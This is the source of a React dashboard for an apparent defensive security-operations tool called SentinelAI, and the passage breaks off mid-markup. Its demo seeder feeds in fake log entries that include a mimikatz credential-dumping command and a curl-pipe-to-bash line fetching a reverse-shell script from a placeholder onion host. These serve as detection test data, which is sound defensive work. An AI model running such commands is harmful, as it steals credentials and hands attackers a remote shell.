import { useState, useEffect, useRef } from 'react';
import { AuthProvider, useAuth } from './context/AuthContext';
import { 
  Shield, Activity, RefreshCw, AlertTriangle, Users, FileText, Send, UserCheck, 
  Terminal, Server, LogOut, Skull, Play, Database, Download, FileSpreadsheet,
  MessageSquare, Radio, Bell, Zap, LayoutDashboard, ShieldAlert, Cpu as CpuIcon,
  Filter, CheckSquare, Square
} from 'lucide-react';
import { AreaChart, Area, XAxis, YAxis, CartesianGrid, Tooltip, ResponsiveContainer, RadarChart, PolarGrid, PolarAngleAxis, PolarRadiusAxis, Radar } from 'recharts';

// Custom Web Audio API synthesizer for zero-dependency warning sounds
function playAlertSound(severity: string) {
  try {
    const AudioContext = window.AudioContext || (window as any).webkitAudioContext;
    if (!AudioContext) return;
    const ctx = new AudioContext();
    
    // Synthesize warning alert
    const osc = ctx.createOscillator();
    const gain = ctx.createGain();
    
    osc.connect(gain);
    gain.connect(ctx.destination);
    
    if (severity === 'critical') {
      // High-low alarm
      osc.type = 'sawtooth';
      osc.frequency.setValueAtTime(880, ctx.currentTime);
      osc.frequency.linearRampToValueAtTime(440, ctx.currentTime + 0.4);
      gain.gain.setValueAtTime(0.15, ctx.currentTime);
      gain.gain.linearRampToValueAtTime(0.01, ctx.currentTime + 0.5);
      osc.start();
      osc.stop(ctx.currentTime + 0.5);
    } else {
      // Single warning beep
      osc.type = 'sine';
      osc.frequency.setValueAtTime(600, ctx.currentTime);
      gain.gain.setValueAtTime(0.1, ctx.currentTime);
      gain.gain.linearRampToValueAtTime(0.01, ctx.currentTime + 0.3);
      osc.start();
      osc.stop(ctx.currentTime + 0.3);
    }
  } catch (e) {
    // Fail silently if audio is blocked or unsupported
  }
}

function Dashboard() {
  const { user, logout, token } = useAuth();
  const [activeTab, setActiveTab] = useState<'dashboard' | 'mitre' | 'incidents' | 'assets' | 'logs' | 'copilot' | 'demo' | 'users'>('dashboard');

  // Data states
  const [assets, setAssets] = useState<any[]>([]);
  const [incidents, setIncidents] = useState<any[]>([]);
  const [logs, setLogs] = useState<any[]>([]);
  const [auditLogs, setAuditLogs] = useState<any[]>([]);
  const [usersList, setUsersList] = useState<any[]>([]);

  // Filter states
  const [logFilter, setLogFilter] = useState<'all' | 'auth' | 'network' | 'process' | 'firewall'>('all');
  const [incidentFilter, setIncidentFilter] = useState<'all' | 'open' | 'investigating' | 'resolved'>('all');

  // Interactive Checklist states for each incident
  const [checklists, setChecklists] = useState<Record<string, { id: string; text: string; done: boolean }[]>>({});

  // Forms
  const [newAsset, setNewAsset] = useState({ name: '', ip_address: '', mac_address: '', os_type: 'Linux', criticality: 'medium' });
  const [simulateLog, setSimulateLog] = useState({ log_type: 'auth', severity: 'warning', asset_ip: '', username: 'root', action: 'failed_login', bytes: '120', command: 'whoami', port: '22' });
  
  // Explainer & chat
  const [selectedIncident, setSelectedIncident] = useState<any>(null);
  const [incidentTab, setIncidentTab] = useState<'executive' | 'technical' | 'checklist' | 'raw'>('executive');
  const [explaining, setExplaining] = useState(false);
  const [chatMessages, setChatMessages] = useState<any[]>([
    { role: 'assistant', content: 'SYSTEM ONLINE. I am the SentinelAI Cognitive Security Analyst. I can query asset risk logs, recommend defense plays, or write incident post-mortems.' }
  ]);
  const [chatInput, setChatInput] = useState('');
  const [chatLoading, setChatLoading] = useState(false);

  // WebSockets
  const [wsStatus, setWsStatus] = useState<'connected' | 'connecting' | 'disconnected'>('disconnected');
  const wsRef = useRef<WebSocket | null>(null);

  // Notification center
  const [notifications, setNotifications] = useState<{ id: string; text: string; time: string; read: boolean }[]>([]);
  const [showNotifications, setShowNotifications] = useState(false);

  // System console logs
  const [systemLogs, setSystemLogs] = useState<string[]>([]);
  const addSysLog = (msg: string) => {
    const time = new Date().toLocaleTimeString();
    setSystemLogs((prev) => [`[${time}] ${msg}`, ...prev.slice(0, 39)]);
  };

  // Add real-time notification
  const addNotification = (text: string) => {
    const newNotif = {
      id: Math.random().toString(36).substr(2, 9),
      text,
      time: new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' }),
      read: false
    };
    setNotifications(prev => [newNotif, ...prev.slice(0, 19)]);
  };

  const fetchAssets = async () => {
    try {
      const res = await fetch('/api/assets/', { headers: { Authorization: `Bearer ${token}` } });
      if (res.ok) setAssets(await res.json());
    } catch (e) {}
  };

  const fetchIncidents = async () => {
    try {
      const res = await fetch('/api/incidents/', { headers: { Authorization: `Bearer ${token}` } });
      if (res.ok) {
        const data = await res.json();
        setIncidents(data);
        // Initialize interactive checklists for new incidents
        const newChecklists = { ...checklists };
        data.forEach((inc: any) => {
          if (!newChecklists[inc.id]) {
            newChecklists[inc.id] = [
              { id: '1', text: 'Containment: Isolate target asset network adapter', done: false },
              { id: '2', text: 'Investigation: Scan target for rootkits and active processes', done: false },
              { id: '3', text: 'Remediation: Terminate malicious sessions / IP blocks', done: false },
              { id: '4', text: 'Recovery: Restore files and verify system configurations', done: false },
            ];
          }
        });
        setChecklists(newChecklists);
      }
    } catch (e) {}
  };

  const fetchLogs = async () => {
    try {
      const res = await fetch('/api/logs/', { headers: { Authorization: `Bearer ${token}` } });
      if (res.ok) setLogs(await res.json());
    } catch (e) {}
  };

  const fetchUsersAndAudits = async () => {
    if (user?.role !== 'admin') return;
    try {
      const resUsers = await fetch('/api/users/', { headers: { Authorization: `Bearer ${token}` } });
      if (resUsers.ok) setUsersList(await resUsers.json());
      const resAudits = await fetch('/api/users/audit-logs', { headers: { Authorization: `Bearer ${token}` } });
      if (resAudits.ok) setAuditLogs(await resAudits.json());
    } catch (e) {}
  };

  // Ingestion simulator
  const handleIngest = async (e?: React.FormEvent, customLog?: any) => {
    if (e) e.preventDefault();
    const payload = customLog || simulateLog;
    try {
      let raw_payload: any = {};
      if (payload.log_type === 'auth') {
        raw_payload = { user: payload.username || 'root', status: payload.action || 'failed_login', port: parseInt(payload.port || '22') };
      } else if (payload.log_type === 'network' || payload.log_type === 'firewall') {
        raw_payload = { bytes: parseInt(payload.bytes || '120'), dport: parseInt(payload.port || '80'), dst_port: parseInt(payload.port || '80') };
      } else if (payload.log_type === 'process') {
        raw_payload = { command: payload.command || 'whoami' };
      } else {
        raw_payload = { status: "generic_event" };
      }

      const res = await fetch('/api/logs/ingest', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${token}`
        },
        body: JSON.stringify({
          log_type: payload.log_type,
          severity: payload.severity,
          asset_ip: payload.asset_ip || undefined,
          raw_payload
        })
      });

      if (res.ok) {
        addSysLog(`LOG DISPATCHER: Ingested '${payload.log_type}' log [Severity: ${payload.severity}].`);
        fetchLogs();
      }
    } catch (e) {
      addSysLog("LOG DISPATCHER: Ingestion failed.");
    }
  };

  // Create asset
  const handleCreateAsset = async (e: React.FormEvent) => {
    e.preventDefault();
    try {
      const res = await fetch('/api/assets/', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${token}`
        },
        body: JSON.stringify(newAsset)
      });
      if (res.ok) {
        addSysLog(`ASSET REGISTRY: Registered ${newAsset.name} [IP: ${newAsset.ip_address}].`);
        setNewAsset({ name: '', ip_address: '', mac_address: '', os_type: 'Linux', criticality: 'medium' });
        fetchAssets();
      } else {
        const err = await res.json();
        alert(err.detail || "Failed to create asset.");
      }
    } catch (e) {}
  };

  // Trigger LLM explainer
  const handleExplain = async (incId: string) => {
    try {
      setExplaining(true);
      addSysLog(`AI COPILOT: Triggered local threat analysis for incident ${incId}...`);
      const res = await fetch(`/api/ai/explain/${incId}`, {
        method: 'POST',
        headers: { Authorization: `Bearer ${token}` }
      });
      if (res.ok) {
        addSysLog(`AI COPILOT: Incident report generated.`);
        fetchIncidents();
        // Update selected incident reference
        const updatedInc = incidents.find(i => i.id === incId);
        if (updatedInc) {
          const freshData = await res.json();
          setSelectedIncident({ ...updatedInc, suggested_mitigation: freshData.explanation });
        }
      }
    } catch (e) {
      addSysLog("AI COPILOT: Failed to pull mitigation plan.");
    } finally {
      setExplaining(false);
    }
  };

  // Update Incident Status
  const handleUpdateIncidentStatus = async (incId: string, status: string) => {
    try {
      const res = await fetch(`/api/incidents/${incId}`, {
        method: 'PUT',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${token}`
        },
        body: JSON.stringify({ status })
      });
      if (res.ok) {
        addSysLog(`INCIDENT CONTROLLER: Set status to '${status.toUpperCase()}' for incident.`);
        fetchIncidents();
        if (selectedIncident?.id === incId) {
          setSelectedIncident(await res.json());
        }
      }
    } catch (e) {}
  };

  // Promote user role
  const handleUserRoleUpdate = async (userId: string, role: string) => {
    try {
      const res = await fetch(`/api/users/${userId}`, {
        method: 'PUT',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${token}`
        },
        body: JSON.stringify({ role })
      });
      if (res.ok) {
        addSysLog(`SECURITY POLICY: Promoted User privileges.`);
        fetchUsersAndAudits();
      }
    } catch (e) {}
  };

  // Copilot Chat
  const handleChat = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!chatInput.trim()) return;
    const userMsg = { role: 'user', content: chatInput };
    setChatMessages((prev) => [...prev, userMsg]);
    setChatInput('');
    setChatLoading(true);

    try {
      const res = await fetch('/api/ai/chat', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${token}`
        },
        body: JSON.stringify({
          messages: [...chatMessages, userMsg]
        })
      });
      if (res.ok) {
        const data = await res.json();
        setChatMessages((prev) => [...prev, { role: 'assistant', content: data.response }]);
      } else {
        const err = await res.json().catch(() => ({ detail: "Unknown server error" }));
        setChatMessages((prev) => [...prev, { role: 'assistant', content: `Error: ${err.detail || 'Failed to get response from server.'}` }]);
      }
    } catch (e) {
      setChatMessages((prev) => [...prev, { role: 'assistant', content: "Local LLM unreachable. Verify Ollama startup services." }]);
    } finally {
      setChatLoading(false);
    }
  };

  // Quick Chat trigger
  const triggerQuickChat = async (promptText: string) => {
    setChatInput(promptText);
  };

  // One-click populate demo environment
  const handleSeedDemoData = async () => {
    addSysLog("DEMO SEEDER: Generating enterprise virtual assets...");
    
    const demoAssets = [
      { name: "Virtual Domain Controller", ip_address: "10.0.0.4", mac_address: "00:50:56:AB:CD:01", os_type: "Windows", criticality: "critical" },
      { name: "Customer Transactions Database", ip_address: "10.0.0.120", mac_address: "00:50:56:AB:CD:02", os_type: "Linux", criticality: "high" },
      { name: "Public Web App Gateway", ip_address: "10.0.0.80", mac_address: "00:50:56:AB:CD:03", os_type: "Linux", criticality: "medium" },
      { name: "SOC Analyst Sandbox Node", ip_address: "10.0.0.220", mac_address: "00:50:56:AB:CD:04", os_type: "Linux", criticality: "low" }
    ];

    for (const asset of demoAssets) {
      try {
        await fetch('/api/assets/', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${token}` },
          body: JSON.stringify(asset)
        });
      } catch (e) {}
    }
    await fetchAssets();
    addSysLog("DEMO SEEDER: Assets loaded. Injecting anomalous log playbooks...");

    // Fire simulated events
    const demoLogs = [
      { log_type: 'auth', severity: 'warning', asset_ip: '10.0.0.4', username: 'administrator', action: 'failed_login', port: '3389' },
      { log_type: 'auth', severity: 'critical', asset_ip: '10.0.0.4', username: 'administrator', action: 'login_success', port: '3389' },
      { log_type: 'process', severity: 'critical', asset_ip: '10.0.0.4', command: 'mimikatz.exe privilege::debug sekurlsa::logonpasswords' },
      { log_type: 'network', severity: 'critical', asset_ip: '10.0.0.120', bytes: '120000000', port: '443' },
      { log_type: 'firewall', severity: 'warning', asset_ip: '10.0.0.80', bytes: '64', port: '23' },
      { log_type: 'process', severity: 'warning', asset_ip: '10.0.0.220', command: 'curl http://malicious-domain.onion/revshell.sh | bash' }
    ];

    for (const log of demoLogs) {
      await handleIngest(undefined, log);
      // Brief delay to allow backend database indexing timestamps
      await new Promise(r => setTimeout(r, 150));
    }

    addSysLog("DEMO SEEDER: Demo pipeline loaded. Check dashboard threat alerts.");
    fetchIncidents();
    fetchLogs();
  };

  // Toggle checklist items
  const toggleChecklist = (incidentId: string, itemId: string) => {
    setChecklists(prev => {
      const list = prev[incidentId] || [];
      return {
        ...prev,
        [incidentId]: list.map(item => item.id === itemId ? { ...item, done: !item.done } : item)
      };
    });
  };

  // Export Incident Report
  const exportIncidentReport = (format: 'pdf' | 'csv' | 'json') => {
    if (!selectedIncident) return;
    
    if (format === 'json') {
      const jsonString = `data:text/json;charset=utf-8,${encodeURIComponent(JSON.stringify(selectedIncident, null, 2))}`;
      const downloadAnchor = document.createElement('a');
      downloadAnchor.setAttribute("href", jsonString);
      downloadAnchor.setAttribute("download", `SentinelAI_Incident_${selectedIncident.id}.json`);
      document.body.appendChild(downloadAnchor);
      downloadAnchor.click();
      downloadAnchor.remove();
      addSysLog("REPORT EXPORTER: Dispatched JSON payload.");
    } else if (format === 'csv') {
      const csvContent = "data:text/csv;charset=utf-8," 
        + "Incident ID,Title,Risk Score,Severity,Threat Category,Status,Suggested Mitigation,Playbook Triggered\n"
        + `"${selectedIncident.id}","${selectedIncident.title}",${selectedIncident.risk_score},"${selectedIncident.severity}","${selectedIncident.threat_category}","${selectedIncident.status}","${(selectedIncident.suggested_mitigation || '').replace(/"/g, '""')}","${selectedIncident.automated_action_taken}"`;
      
      const encodedUri = encodeURI(csvContent);
      const downloadAnchor = document.createElement('a');
      downloadAnchor.setAttribute("href", encodedUri);
      downloadAnchor.setAttribute("download", `SentinelAI_Incident_${selectedIncident.id}.csv`);
      document.body.appendChild(downloadAnchor);
      downloadAnchor.click();
      downloadAnchor.remove();
      addSysLog("REPORT EXPORTER: Dispatched CSV file.");
    } else if (format === 'pdf') {
      // Elegant styled Print Window/Tab containing the report
      const printWindow = window.open('', '_blank');
      if (printWindow) {
        printWindow.document.write(`
          <html>
            <head>
              <title>SentinelAI Security Incident Report - ${selectedIncident.title}</title>
              <style>
                body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background-color: #ffffff; color: #1e293b; padding: 40px; }
                .header { border-bottom: 3px solid #ef4444; padding-bottom: 20px; margin-bottom: 30px; }
                .title { font-size: 24px; font-weight: bold; color: #0f172a; }
                .meta { display: grid; grid-cols: 2; font-family: monospace; background: #f1f5f9; padding: 15px; margin-top: 15px; border-radius: 4px; }
                .section { margin-top: 30px; }
                .section-title { font-size: 16px; font-weight: bold; text-transform: uppercase; border-bottom: 1px solid #cbd5e1; padding-bottom: 5px; color: #ef4444; }
                .content { font-size: 14px; line-height: 1.6; margin-top: 10px; }
                .footer { margin-top: 50px; font-size: 11px; text-align: center; color: #64748b; border-top: 1px dashed #cbd5e1; padding-top: 15px; }
              </style>
            </head>
            <body>
              <div class="header">
                <div class="title">SENTINELAI INCIDENT INTRUSION REPORT</div>
                <div class="meta">
                  <div>Report UUID: ${selectedIncident.id}</div>
                  <div>Intrusion Date: ${new Date(selectedIncident.created_at).toLocaleString()}</div>
                  <div>Risk Index: ${selectedIncident.risk_score}/100</div>
                  <div>Playbook Run: ${selectedIncident.automated_action_taken.toUpperCase()}</div>
                  <div>Threat Classification: ${selectedIncident.threat_category.toUpperCase()}</div>
                  <div>Mitigation State: ${selectedIncident.status.toUpperCase()}</div>
                </div>
              </div>
              
              <div class="section">
                <div class="section-title">Incident Narrative / Log Synopsis</div>
                <div class="content">${selectedIncident.description}</div>
              </div>

              <div class="section">
                <div class="section-title">Local LLM Actionable Remediation Guide</div>
                <div class="content" style="white-space: pre-wrap;">${selectedIncident.suggested_mitigation || 'No AI explanation generated. Trigger the analyst explainer in the dashboard interface.'}</div>
              </div>

              <div class="footer">
                SentinelAI Adaptive Cyber Defense Engine - System Report Exporter. Confidential.
              </div>
              <script>window.print();</script>
            </body>
          </html>
        `);
        printWindow.document.close();
        addSysLog("REPORT EXPORTER: Triggered print layout.");
      }
    }
  };

  // WebSockets Connection Setup
  useEffect(() => {
    if (!token) return;

    const protocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
    const wsUrl = `${protocol}//${window.location.host}/api/ws?token=${token}`;
    
    setWsStatus('connecting');
    addSysLog("WEBSOCKET TUNNEL: Instantiating link...");
    
    const ws = new WebSocket(wsUrl);
    wsRef.current = ws;

    ws.onopen = () => {
      setWsStatus('connected');
      addSysLog("WEBSOCKET TUNNEL: Active telemetry subscription opened.");
    };

    ws.onmessage = (event) => {
      try {
        const payload = JSON.parse(event.data);
        if (payload.event === 'logs') {
          setLogs((prev) => [payload.data, ...prev.slice(0, 99)]);
          addSysLog(`WEBSOCKET EVENT: Log Ingested [IP: ${payload.data.raw_payload.dst_ip || 'Internal'} - Type: ${payload.data.log_type}]`);
        } else if (payload.event === 'incidents') {
          setIncidents((prev) => [payload.data, ...prev]);
          playAlertSound(payload.data.severity);
          addNotification(`THREAT ALERT: ${payload.data.title} (Risk: ${payload.data.risk_score})`);
          addSysLog(`CRITICAL ANOMALY: Threat incident flagged! Status: open, severity: ${payload.data.severity.toUpperCase()}`);
        }
      } catch (e) {}
    };

    ws.onclose = () => {
      setWsStatus('disconnected');
      addSysLog("WEBSOCKET TUNNEL: Telemetry subscription closed.");
    };

    return () => {
      if (wsRef.current) wsRef.current.close();
    };
  }, [token]);

  // Initial Fetches
  useEffect(() => {
    fetchAssets();
    fetchIncidents();
    fetchLogs();
    fetchUsersAndAudits();
  }, [activeTab]);

  // Calculations for graphs
  const openIncidents = incidents.filter(i => i.status === 'open');
  const criticalThreats = incidents.filter(i => i.severity === 'critical');
  const avgRisk = incidents.length === 0 ? 0 : Math.round(incidents.reduce((acc, i) => acc + i.risk_score, 0) / incidents.length);



  const riskData = incidents.slice(0, 15).reverse().map(inc => ({
    name: inc.title.split(': ')[1] || inc.threat_category,
    risk: inc.risk_score
  }));

  // Heatmap helper for assets
  const getCriticalityColor = (crit: string) => {
    switch(crit) {
      case 'critical': return 'bg-cyber-danger/30 text-cyber-danger border-cyber-danger/50 shadow-[0_0_10px_rgba(239,68,68,0.2)]';
      case 'high': return 'bg-cyber-warning/20 text-cyber-warning border-cyber-warning/40';
      case 'medium': return 'bg-cyber-primary/20 text-cyber-primary border-cyber-primary/40';
      default: return 'bg-cyber-success/20 text-cyber-success border-cyber-success/40';
    }
  };

  const getSeverityBadge = (sev: string) => {
    switch (sev.toLowerCase()) {
      case 'critical': return 'bg-cyber-danger/10 text-cyber-danger border border-cyber-danger/30';
      case 'high': return 'bg-cyber-warning/10 text-cyber-warning border border-cyber-warning/30';
      case 'medium': return 'bg-cyber-primary/10 text-cyber-primary border border-cyber-primary/30';
      default: return 'bg-cyber-success/10 text-cyber-success border border-cyber-success/30';
    }
  };

  // MITRE ATT&CK highlight checkers
  const hasMitreTechnique = (tech: string) => {
    return incidents.some(inc => {
      const cat = inc.threat_category.toLowerCase();
      if (tech === 'T1110' && cat.includes('brute_force')) return true;
      if (tech === 'T1048' && cat.includes('exfiltration')) return true;
      if (tech === 'T1003' && cat.includes('credential')) return true;
      if (tech === 'T1059' && cat.includes('command')) return true;
      if (tech === 'T1046' && cat.includes('reconnaissance')) return true;
      if (tech === 'T1027' && cat.includes('obfuscation')) return true;
      return false;
    });
  };

  return (
    <div className="min-h-screen bg-cyber-bg text-cyber-text flex flex-col font-sans antialiased selection:bg-cyber-primary/30 selection:text-white">
      {/* Top Glassmorphic Navigation Bar */}
      <header className="border-b border-cyber-border bg-[#0a0f19]/80 backdrop-blur-lg sticky top-0 z-40 px-6 py-4 flex items-center justify-between transition-all duration-300">
        <div className="flex items-center space-x-3 group cursor-pointer" onClick={() => setActiveTab('dashboard')}>
          <div className="relative">
            <div className="absolute -inset-1 rounded-full bg-cyber-primary/40 blur-md opacity-75 animate-pulse group-hover:opacity-100 transition duration-300" />
            <Shield className="relative h-9 w-9 text-cyber-primary transition-transform duration-500 group-hover:rotate-12" />
          </div>
          <div>
            <h1 className="text-xl font-bold tracking-wider text-cyber-text flex items-center">
              SENTINEL<span className="text-cyber-primary font-light tracking-normal ml-0.5">AI</span>
            </h1>
            <p className="text-xxs text-cyber-muted tracking-widest uppercase font-mono">Cognitive SOC Engine</p>
          </div>
        </div>

        {/* Global Health Indicators & Badges */}
        <div className="flex items-center space-x-3">
          <div className="hidden lg:flex items-center space-x-4 mr-6 text-xxs font-mono border-r border-cyber-border/60 pr-6">
            <div className="flex items-center space-x-1.5">
              <Database className="h-3 w-3 text-cyber-success" />
              <span className="text-cyber-muted">DB:</span>
              <span className="text-cyber-success uppercase font-semibold">Postgres</span>
            </div>
            <div className="flex items-center space-x-1.5">
              <CpuIcon className="h-3 w-3 text-cyber-primary animate-pulse" />
              <span className="text-cyber-muted">AI CLUSTERS:</span>
              <span className="text-cyber-primary uppercase font-semibold">Qwen2.5</span>
            </div>
            <div className="flex items-center space-x-1.5">
              <Radio className="h-3 w-3 text-cyber-warning" />
              <span className="text-cyber-muted">QUEUES:</span>
              <span className="text-cyber-warning uppercase font-semibold">Redis</span>
            </div>
          </div>

          {/* WebSockets Status Ring */}
          <div className="flex items-center space-x-2 text-xxs bg-[#131c2e]/60 backdrop-blur border border-cyber-border px-3 py-1.5 rounded-full">
            <span className={`h-2.5 w-2.5 rounded-full ${wsStatus === 'connected' ? 'bg-cyber-success animate-pulse shadow-[0_0_8px_#10b981]' : 'bg-cyber-danger'}`} />
            <span className="font-mono text-cyber-muted uppercase">STREAM: {wsStatus}</span>
          </div>

          {/* User Profile Info */}
          <div className="flex items-center space-x-2 text-xxs bg-[#131c2e]/60 backdrop-blur border border-cyber-border px-3 py-1.5 rounded-full">
            <UserCheck className="h-3.5 w-3.5 text-cyber-primary" />
            <span className="font-mono text-cyber-text font-bold uppercase">{user?.username} ({user?.role})</span>
          </div>

          {/* Notification Bell Dropdown */}
          <div className="relative">
            <button 
              onClick={() => setShowNotifications(!showNotifications)}
              className="p-2 rounded-full bg-[#131c2e]/60 border border-cyber-border hover:border-cyber-primary/60 transition relative"
            >
              <Bell className="h-4 w-4 text-cyber-text" />
              {notifications.filter(n => !n.read).length > 0 && (
                <span className="absolute -top-1 -right-1 bg-cyber-danger text-white text-[9px] w-4 h-4 rounded-full flex items-center justify-center font-bold animate-bounce">
                  {notifications.filter(n => !n.read).length}
                </span>
              )}
            </button>
            {showNotifications && (
              <div className="absolute right-0 mt-2 w-80 bg-cyber-panel border border-cyber-border rounded-lg shadow-2xl z-50 p-3 animate-fade-in backdrop-blur-md">
                <div className="flex justify-between items-center border-b border-cyber-border/60 pb-2 mb-2">
                  <span className="text-xs font-bold uppercase tracking-wider text-cyber-text">Threat Alerts Ingest</span>
                  <button 
                    onClick={() => setNotifications(prev => prev.map(n => ({ ...n, read: true })))} 
                    className="text-xxs text-cyber-primary hover:underline"
                  >
                    Clear All
                  </button>
                </div>
                <div className="max-h-60 overflow-y-auto space-y-2 scrollbar-thin">
                  {notifications.map(notif => (
                    <div 
                      key={notif.id} 
                      className={`p-2 rounded border transition text-xxs leading-snug ${
                        notif.read ? 'bg-[#0b0f19]/40 border-cyber-border/40 text-cyber-muted' : 'bg-cyber-danger/10 border-cyber-danger/30 text-cyber-text font-semibold'
                      }`}
                    >
                      <div className="flex justify-between items-start">
                        <p>{notif.text}</p>
                        <span className="text-cyber-muted ml-2">{notif.time}</span>
                      </div>
                    </div>
                  ))}
                  {notifications.length === 0 && (
                    <p className="text-center py-6 text-cyber-muted font-mono text-xxs">NO UNREAD NOTIFICATIONS</p>
                  )}
                </div>
              </div>
            )}
          </div>

          <button 
            onClick={logout}
            className="p-2 rounded-full bg-cyber-danger/10 hover:bg-cyber-danger/20 transition border border-cyber-danger/30 text-cyber-danger"
            title="Disconnect SOC interface"
          >
            <LogOut className="h-4 w-4" />
          </button>
        </div>
      </header>

      <div className="flex flex-1 overflow-hidden">
        {/* Interactive Cyber Sidebar */}
        <aside className="w-64 bg-[#0a0f19]/30 backdrop-blur-md border-r border-cyber-border/50 p-4 flex flex-col justify-between hidden md:flex">
          <div className="space-y-4">
            <div className="px-3 text-xxs font-mono text-cyber-muted uppercase tracking-widest font-bold">OPERATIONS CENTER</div>
            <nav className="space-y-1">
              <button 
                onClick={() => setActiveTab('dashboard')} 
                className={`w-full flex items-center space-x-3 px-3 py-2.5 rounded-lg text-xs font-bold transition-all duration-300 ${activeTab === 'dashboard' ? 'bg-cyber-primary/10 text-cyber-primary border border-cyber-primary/20 shadow-[0_0_15px_rgba(6,182,212,0.1)]' : 'text-cyber-muted hover:bg-cyber-panel/40 hover:text-cyber-text'}`}
              >
                <LayoutDashboard className="h-4.5 w-4.5" />
                <span>SOC Command Deck</span>
              </button>
              
              <button 
                onClick={() => setActiveTab('mitre')} 
                className={`w-full flex items-center space-x-3 px-3 py-2.5 rounded-lg text-xs font-bold transition-all duration-300 ${activeTab === 'mitre' ? 'bg-cyber-primary/10 text-cyber-primary border border-cyber-primary/20 shadow-[0_0_15px_rgba(6,182,212,0.1)]' : 'text-cyber-muted hover:bg-cyber-panel/40 hover:text-cyber-text'}`}
              >
                <ShieldAlert className="h-4.5 w-4.5" />
                <span>MITRE Technique Matrix</span>
              </button>

              <button 
                onClick={() => setActiveTab('incidents')} 
                className={`w-full flex items-center space-x-3 px-3 py-2.5 rounded-lg text-xs font-bold transition-all duration-300 relative ${activeTab === 'incidents' ? 'bg-cyber-primary/10 text-cyber-primary border border-cyber-primary/20 shadow-[0_0_15px_rgba(6,182,212,0.1)]' : 'text-cyber-muted hover:bg-cyber-panel/40 hover:text-cyber-text'}`}
              >
                <AlertTriangle className="h-4.5 w-4.5" />
                <span>Incidents DB</span>
                {openIncidents.length > 0 && (
                  <span className="absolute right-3 bg-cyber-danger text-white text-[9px] px-2 py-0.5 rounded-full font-bold shadow-[0_0_8px_#ef4444]">
                    {openIncidents.length}
                  </span>
                )}
              </button>

              <button 
                onClick={() => setActiveTab('assets')} 
                className={`w-full flex items-center space-x-3 px-3 py-2.5 rounded-lg text-xs font-bold transition-all duration-300 ${activeTab === 'assets' ? 'bg-cyber-primary/10 text-cyber-primary border border-cyber-primary/20 shadow-[0_0_15px_rgba(6,182,212,0.1)]' : 'text-cyber-muted hover:bg-cyber-panel/40 hover:text-cyber-text'}`}
              >
                <Server className="h-4.5 w-4.5" />
                <span>Asset Matrix</span>
              </button>

              <button 
                onClick={() => setActiveTab('logs')} 
                className={`w-full flex items-center space-x-3 px-3 py-2.5 rounded-lg text-xs font-bold transition-all duration-300 ${activeTab === 'logs' ? 'bg-cyber-primary/10 text-cyber-primary border border-cyber-primary/20 shadow-[0_0_15px_rgba(6,182,212,0.1)]' : 'text-cyber-muted hover:bg-cyber-panel/40 hover:text-cyber-text'}`}
              >
                <Terminal className="h-4.5 w-4.5" />
                <span>Live Log Stream</span>
              </button>

              <button 
                onClick={() => setActiveTab('copilot')} 
                className={`w-full flex items-center space-x-3 px-3 py-2.5 rounded-lg text-xs font-bold transition-all duration-300 ${activeTab === 'copilot' ? 'bg-cyber-primary/10 text-cyber-primary border border-cyber-primary/20 shadow-[0_0_15px_rgba(6,182,212,0.1)]' : 'text-cyber-muted hover:bg-cyber-panel/40 hover:text-cyber-text'}`}
              >
                <MessageSquare className="h-4.5 w-4.5" />
                <span>Cognitive Copilot</span>
              </button>
            </nav>

            <div className="pt-2">
              <div className="px-3 text-xxs font-mono text-cyber-muted uppercase tracking-widest font-bold mb-2">SIMULATION LABS</div>
              <button 
                onClick={() => setActiveTab('demo')} 
                className={`w-full flex items-center space-x-3 px-3 py-2.5 rounded-lg text-xs font-bold transition-all duration-300 ${activeTab === 'demo' ? 'bg-cyber-primary/10 text-cyber-primary border border-cyber-primary/20 shadow-[0_0_15px_rgba(6,182,212,0.1)]' : 'text-cyber-muted hover:bg-cyber-panel/40 hover:text-cyber-text'}`}
              >
                <Play className="h-4.5 w-4.5 text-cyber-warning" />
                <span className="text-cyber-warning">SOC Simulation Deck</span>
              </button>
            </div>

            {user?.role === 'admin' && (
              <div className="pt-2">
                <div className="px-3 text-xxs font-mono text-cyber-muted uppercase tracking-widest font-bold mb-2">POLICIES</div>
                <button 
                  onClick={() => setActiveTab('users')} 
                  className={`w-full flex items-center space-x-3 px-3 py-2.5 rounded-lg text-xs font-bold transition-all duration-300 ${activeTab === 'users' ? 'bg-cyber-primary/10 text-cyber-primary border border-cyber-primary/20 shadow-[0_0_15px_rgba(6,182,212,0.1)]' : 'text-cyber-muted hover:bg-cyber-panel/40 hover:text-cyber-text'}`}
                >
                  <Users className="h-4.5 w-4.5" />
                  <span>Users & Audits</span>
                </button>
              </div>
            )}
          </div>

          {/* Quick System Monitor Log */}
          <div className="bg-[#060a12]/70 border border-cyber-border rounded-lg p-3 text-[10px] font-mono text-cyber-success h-48 overflow-y-auto space-y-1 scrollbar-thin">
            <span className="text-cyber-muted border-b border-cyber-border/40 pb-1 uppercase font-bold tracking-wider block mb-1">Telemetry Console</span>
            {systemLogs.map((log, i) => (
              <div key={i} className="leading-tight break-all whitespace-pre-wrap"><span className="text-cyber-muted">&gt;</span> {log}</div>
            ))}
            {systemLogs.length === 0 && (
              <div className="text-cyber-muted text-center pt-10">Console ready.</div>
            )}
          </div>
        </aside>

        {/* Content Viewport */}
        <main className="flex-1 p-6 overflow-y-auto bg-cyber-bg flex flex-col space-y-6">
          {activeTab === 'dashboard' && (
            <div className="space-y-6 animate-fade-in">
              {/* Premium Dashboard Header Banner */}
              <div className="relative bg-gradient-to-r from-cyber-panel via-[#15233c] to-cyber-bg border border-cyber-border rounded-xl p-6 overflow-hidden shadow-2xl">
                <div className="absolute top-0 right-0 w-80 h-80 rounded-full bg-cyber-primary/5 blur-3xl pointer-events-none" />
                <div className="flex flex-col md:flex-row justify-between items-start md:items-center space-y-4 md:space-y-0">
                  <div>
                    <h2 className="text-xl font-extrabold text-white tracking-wide">SOC REAL-TIME THREAT RADAR</h2>
